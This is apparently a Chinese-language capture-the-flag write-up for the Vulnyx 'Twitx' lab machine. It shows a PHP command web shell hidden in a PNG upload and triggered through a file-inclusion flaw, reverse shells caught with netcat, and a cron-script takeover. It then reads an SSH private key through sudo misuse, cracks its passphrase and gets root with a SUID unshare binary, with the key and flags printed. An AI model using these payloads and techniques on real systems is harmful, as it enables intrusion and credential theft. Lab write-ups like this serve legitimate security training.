---
date: 2025-02-09T21:40:04+08:00
title : 'Vulnyx-Twitx'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sVC -O 192.168.1.42 -p 22,80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey:
|   256 bc:cd:ce:6e:98:09:e5:60:d2:f3:96:74:eb:3f:cc:e3 (ECDSA)
|_  256 b0:38:0c:1c:76:d0:de:64:0a:c4:07:89:4b:71:69:86 (ED25519)
80/tcp open  http    Apache httpd 2.4.59 ((Debian))
|_http-server-header: Apache/2.4.59 (Debian)
|_http-title: Apache2 Debian Default Page: It works
MAC Address: 08:00:27:B6:F0:25 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ gobuster dir -u http://192.168.1.42/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,zip
/info.php             (Status: 200) [Size: 77539]
/index.html           (Status: 200) [Size: 10701]
/javascript           (Status: 301) [Size: 317] [--> http://192.168.1.42/javascript/]
/note                 (Status: 200) [Size: 74]

$ curl http://192.168.1.42/note
Recuerda contratar certificado del dominio twitx.nyx para el lanzamiento.
```

请记住使用 twitx.nyx 域证书进行发布。

```text
$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
192.168.1.42    twitx.nyx

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters

$ gobuster dir -u http://twitx.nyx/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,zip
/index.php            (Status: 200) [Size: 33241]
/user                 (Status: 301) [Size: 305] [--> http://twitx.nyx/user/]
/assets               (Status: 301) [Size: 307] [--> http://twitx.nyx/assets/]
/upload               (Status: 301) [Size: 307] [--> http://twitx.nyx/upload/]
/css                  (Status: 301) [Size: 304] [--> http://twitx.nyx/css/]
/includes             (Status: 301) [Size: 309] [--> http://twitx.nyx/includes/]
/js                   (Status: 301) [Size: 303] [--> http://twitx.nyx/js/]
/private.php          (Status: 302) [Size: 0] [--> /?error=Zona+privada#registrate]
/javascript           (Status: 301) [Size: 311] [--> http://twitx.nyx/javascript/]
```

看到有一个注册的页面可以上传照片

准备一张 PNG 的图片

```text
$ exiftool -comment='<?php if(isset($_REQUEST["cmd"])){ echo "<pre>"; $cmd = ($_REQUEST["cmd"]); system($cmd); echo "</pre>"; die; }?>' 1.png
```

或者

```text
$ echo '<?php if(isset($_REQUEST["cmd"])){  echo "<pre>"; $cmd = ($_REQUEST["cmd"]); system($cmd); echo "</pre>"; die; }?>' >> 1.png
$ cat 1.png_original 1.php > reverse.png
```

填好注册信息然后上传

```text
123123123
dingtom@dingtom.com
dingtom@
dingtom@
```

然后我们可以注意到

可以看到这里有一个混淆

```text
document.write(unescape('<form method="post" action="?i">
                            <div class="mb-4 row">
                                <div class="form-floating mb-3">
                                    <input class="form-control" id="email" type="email" name="email"
                                        required="required" />
                                    <label for="email">Email </label>
                                </div>
                                <!-- Password number input-->
                                <div class="form-floating mb-3">
                                    <input class="form-control" id="password" type="password" name="password"
                                        required="required" />
                                    <label for="password">Contraseña</label>
                                </div>


                            </div>
                            <button class="btn btn-secondary me-5">
                                <i class="fa-solid fa-right-to-bracket me-2"></i>Log-in
                            </button>
                            <button class="btn btn-primary" type="button" data-bs-dismiss="modal">
                                <i class="fas fa-xmark fa-fw"></i>
                                Cerrar
                            </button>
                            </form>'));
```

这是一个登录框

解混淆

```text
countdown.js:
```

// 创建自执行函数并返回倒计时模块对象

```text
var countdown = function () {
```

// 计算添加指定月份后的天数差

```text
function calculateMonthDifference(startDate, monthsToAdd) {
var startTime = startDate.getTime();
```

startDate.setMonth(startDate.getMonth() + monthsToAdd); // 添加月份

return Math.round((startDate.getTime() - startTime) / 86400000); // 转换为天数差

```text
}
```

// 计算到次月第一天的周数差

```text
function calculateWeekDifference(startDate) {
    var startTime = startDate.getTime();
    var nextMonth = new Date(startTime);
```

nextMonth.setMonth(startDate.getMonth() + 1); // 设置为次月

return Math.round((nextMonth.getTime() - startTime) / 86400000); // 计算天数差

```text
}
```

// 调整日期对象的通用方法

```text
function adjustDate(a, b) {
```

// 确保b是有效的Date对象

```text
    b = (b instanceof Date || (b !== null && isFinite(b))) ? new Date(+b) : new Date;
    if (!a) return b;
```

// 处理时间差值

```text
    var delta = +a.value || 0;
    if (delta) return b.setTime(b.getTime() + delta), b;
```

// 遍历时间单位进行日期调整

```text
    var timeUnits = ['milliseconds', 'seconds', 'minutes', 'hours', 'weeks', 'days', 'months', 'years'];
    for (var unit of timeUnits) {
        if (+a[unit]) {
```

// 动态调用对应的set方法

```text
            b['set' + unit.charAt(0).toUpperCase() + unit.slice(1)](
                b['get' + unit.charAt(0).toUpperCase() + unit.slice(1)]() + +a[unit]
            );
        }
    }
    return b;
}
```

// 格式化时间单位显示

```text
function formatTime(unit, labelIndex) {
    return unit ? `${unit} ${labels[labelIndex]}` : '';
}
```

// 标准化日期单位（处理进位）

```text
function normalizeDate(a, b, scaleFactor, roundPrecision) {
    var scaleFactors = {
        milliseconds: 1,
        seconds: 60,
        minutes: 60,
        hours: 24,
        days: 7,
```

weeks: 4.348,  // 平均每月周数

```text
        months: 12,
        years: 10,
        decades: 10,
        centuries: 10,
        millennia: 10
    };
```

// 处理单位进位和借位

```text
    for (let [unit, scale] of Object.entries(scaleFactors)) {
        if (a[unit] < 0) {
            b[unit] += scale * a[unit];
            delete a[unit];
        }
        if (a[unit] > scale) {
            a[unit] -= scale * a[unit];
            b[unit] = Math.floor(a[unit] / scale);
        }
    }
    return b;
}
```

// 计算两个日期之间的差异

```text
function calculateDifference(a, b, c, d, e) {
    var currentDate = new Date();
    a.start = b || currentDate;
    a.end = c || currentDate;
    a.units = d;
```

// 计算总毫秒差并处理负值

```text
    a.value = a.end.getTime() - a.start.getTime();
    if (a.value < 0) {
        currentDate = a.end;
        a.end = a.start;
        a.start = currentDate;
    }
```

// 设置参考月份（每月15日作为中间点）

```text
    a.refMonth = new Date(a.start.getFullYear(), a.start.getMonth(), 15, 12, 0, 0);
```

// 初始化所有时间单位

```text
    a.millennia = a.centuries = a.decades = a.years = a.months =
    a.weeks = a.days = a.hours = a.minutes = a.seconds = a.milliseconds = 0;
```

// 计算各时间单位差异

```text
    var timeUnits = ['millennia', 'centuries', 'decades', 'years',
                    'months', 'weeks', 'days', 'hours', 'minutes',
                    'seconds', 'milliseconds'];
    timeUnits.forEach(function (unit) {
        a[unit] = a.end[unit] - a.start[unit];
    });

    return a;
}
```

// 标签配置对象

```text
var labels = {
    singular: "milisecond; second; minute; hour; day; week; month; year; decade; century; millennium".split(";"),
    plural: "milliseconds; seconds; minutes; hours; days; weeks; months; years; decades; centuries; millennia".split(";"),
```

last: "and",        // 最后连接词

delim: ", ",        // 分隔符

empty: "",          // 空值显示

formatNumber: function (num) { return num; },  // 数字格式化函数

formatter: formatTime  // 时间格式化函数

```text
};
```

// 主要导出对象

```text
var d = {
```

// 时间单位位掩码常量

```text
    MILLISECONDS: 1,
    SECONDS: 2,
    MINUTES: 4,
    HOURS: 8,
    DAYS: 16,
    WEEKS: 32,
    MONTHS: 64,
    YEARS: 128,
    DECADES: 256,
    CENTURIES: 512,
    MILLENNIA: 1024,
    DEFAULTS: 222,
    ALL: 2047,
```

// 设置格式化配置

```text
    setFormat: function (formatConfig) {
        if (formatConfig) {
```

// 处理单复数标签

```text
            if (formatConfig.singular || formatConfig.plural) {
                var singularLabels = formatConfig.singular || [];
                singularLabels = singularLabels.split ? singularLabels.split("|") : singularLabels;
                var pluralLabels = formatConfig.plural || [];
                pluralLabels = pluralLabels.split ? pluralLabels.split("|") : pluralLabels;
```

// 更新标签（最多处理前10个）

```text
                for (var i = 0; i < 10; i++) {
                    labels.singular[i] = singularLabels[i] || labels.singular[i];
                    labels.plural[i] = pluralLabels[i] || labels.plural[i];
                }
            }
```

// 更新其他配置项

```text
            if (typeof formatConfig.last === 'string') labels.last = formatConfig.last;
            if (typeof formatConfig.delim === 'string') labels.delim = formatConfig.delim;
            if (typeof formatConfig.empty === 'string') labels.empty = formatConfig.empty;
            if (typeof formatConfig.formatNumber === 'function') labels.formatNumber = formatConfig.formatNumber;
            if (typeof formatConfig.formatter === 'function') labels.formatter = formatConfig.formatter;
        }
    },
```

// 重置格式化配置

```text
    resetFormat: function () {
        labels.singular = "milisecond; second; minute; hour; day; week; month; year; decade; century; millennium".split(";");
        labels.plural = "milliseconds; seconds; minutes; hours; days; weeks; months; years; decades; centuries; millennia".split(";");
        labels.last = "and";
        labels.delim = ", ";
        labels.empty = "";
        labels.formatNumber = function (num) { return num; };
        labels.formatter = formatTime;
    },
```

// 设置标签的快捷方法

```text
    setLabels: function (singularLabels, pluralLabels, last, delim, empty, formatNumber, formatter) {
        this.setFormat({
            singular: singularLabels,
            plural: pluralLabels,
            last: last,
            delim: delim,
            empty: empty,
            formatNumber: formatNumber,
            formatter: formatter
        });
    },
```

// 重置标签

```text
    resetLabels: function () {
        this.resetFormat();
    }
};
```

// 模块导出处理

```text
if (typeof module !== 'undefined' && module.exports) {
```

module.exports = d;  // Node.js环境

```text
} else if (typeof window !== 'undefined' && typeof window.define === 'function' && window.define.amd) {
```

window.define("countdown", [], function () { return d; });  // AMD规范

```text
}

return d;
```

}(); // 立即执行函数返回d对象

```text
sctipt.js:
window.addEventListener('DOMContentLoaded', event => {
```

// 导航栏动态高度

```text
    const navbarShrink = () => {
        const navbar = document.querySelector('#mainNav');
        if (!navbar) return;
        navbar.classList.toggle('navbar-shrink', window.scrollY !== 0);
    };
    navbarShrink();
    document.addEventListener('scroll', navbarShrink);
```

// 滚动高亮

```text
    new bootstrap.ScrollSpy(document.body, {
        target: '#mainNav',
        rootMargin: '0px 0px -40%'
    });
```

// 移动端菜单交互

```text
    const navToggler = document.querySelector('.navbar-toggler');
    document.querySelectorAll('#navbarResponsive .nav-link').forEach(link => {
        link.addEventListener('click', () => {
            if (window.getComputedStyle(navToggler).display !== 'none') {
                navToggler.click();
            }
        });
    });
```

// 核心倒计时

```text
    const countdownEl = document.querySelector('#countdown');
    let remainingTime = countdown(dateFinish);

    const timer = setInterval(() => {
        remainingTime = countdown(dateFinish);

        if (remainingTime.value > 0) {
            clearInterval(timer);
            countdownEl.innerHTML = `
                <a class="btn btn-xl btn-outline-light mt-3"
                   data-bs-toggle="modal"
                   href="#portfolioModal6">
                    <i class="fa-solid fa-right-to-bracket me-2"></i>
                    Log-in
                </a>`;
            document.querySelector('#menulogin').classList.remove('d-none');
        } else {
            countdownEl.innerHTML =
                `Próximamente<br>${remainingTime.toHTML('strong')}`;
        }
    }, 1000);
});
```

F12 控制台输入 dateFinish = new Date(你的想要的时间);

登录之后在 MI PERDIL 里面可以进去下面的页面

这个链接存在着执行非PHP文件的漏洞

```text
http://twitx.nyx/private.php?folder=user&file=profile.php
```

获得图片地址

```text
http://twitx.nyx/upload/21932577867a9624174e059.55535817.png
```

构造 payload

访问 http://twitx.nyx/private.php?folder=upload&file=21932577867a9624174e059.55535817.png

```text
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.70] 60142
Linux twitx 6.1.0-21-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.1.90-1 (2024-05-03) x86_64 GNU/Linux
 03:20:49 up 2 min,  0 user,  load average: 0.00, 0.00, 0.00
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$

www-data@twitx:/$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
lenam:x:1000:1000:Lenam,,,:/home/lenam:/bin/bash
messagebus:x:100:107::/nonexistent:/usr/sbin/nologin
sshd:x:101:65534::/run/sshd:/usr/sbin/nologin
timer:x:1001:1001::/home/timer:/bin/bash
mysql:x:102:110:MySQL Server,,,:/nonexistent:/bin/false

www-data@twitx:/tmp$ scp dingtom@192.168.1.32:/home/dingtom/vuln_helper/pspy64 .

www-data@twitx:/tmp$ ./pspy64
...
2025/02/10 03:31:10 CMD: UID=0     PID=2      |
2025/02/10 03:31:10 CMD: UID=0     PID=1      | /sbin/init
2025/02/10 03:32:01 CMD: UID=0     PID=2137   | /usr/sbin/CRON -f
2025/02/10 03:32:01 CMD: UID=0     PID=2138   | /usr/sbin/CRON -f
2025/02/10 03:32:01 CMD: UID=1001  PID=2139   | php /var/www/twitx.nyx/includes/taak.php

timer:x:1001:1001::/home/timer:/bin/bash

www-data@twitx:/tmp$ ls -la /var/www/twitx.nyx/includes/taak.php
-rwxrwxr-x 1 www-data www-data 318 May 12  2024 /var/www/twitx.nyx/includes/taak.php

www-data@twitx:/tmp$ nano /var/www/twitx.nyx/includes/taak.php
<?php
...
?>

$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.70] 44106
SOCKET: Shell has connected! PID: 2283
id
uid=1001(timer) gid=1001(timer) grupos=1001(timer)

timer@twitx:/home$ LFILE=/home/lenam/.ssh/id_rsa
timer@twitx:/home$ sudo ascii85 "$LFILE" | ascii85 --decode
-----BEGIN OPENSSH PRIVATE KEY-----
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
4lWiSQ==
-----END OPENSSH PRIVATE KEY-----

$ ssh2john id2_rsa > id_rsa.hash
$ john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
patricia         (id2_rsa)

$ ssh -i id2_rsa lenam@192.168.1.70
Enter passphrase for key 'id2_rsa':patricia

lenam@twitx:~$ cat 3MWTQmznOuGwrSeFinfw-user.txt
13649997b737eb43fc66996c32d6b2fb

lenam@twitx:~$ find / -perm -4000 -type f 2>/dev/null
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/bin/gpasswd
/usr/bin/mount
/usr/bin/chfn
/usr/bin/passwd
/usr/bin/chsh
/usr/bin/newgrp
/usr/bin/umount
/usr/bin/su
/usr/bin/sudo
/home/lenam/look/inside/unshare

lenam@twitx:~/look/inside$ ./unshare -r /bin/sh
# bash
bash: no se puede establecer el uid 65534: uid efectivo 0: Argumento inválido
bash: no se puede establecer gid a 65534: gid efectivo 0: Argumento inválido
bash-5.2$ id
uid=65534(nobody) gid=65534(nogroup) euid=0(root) egid=0(root) grupos=0(root),65534(nogroup)

bash-5.2$ cat ZAOpvNqyn2wUkGUlWk0E-root.txt
fec704ee498ca0c2d4b896b29d8b1f5d
```
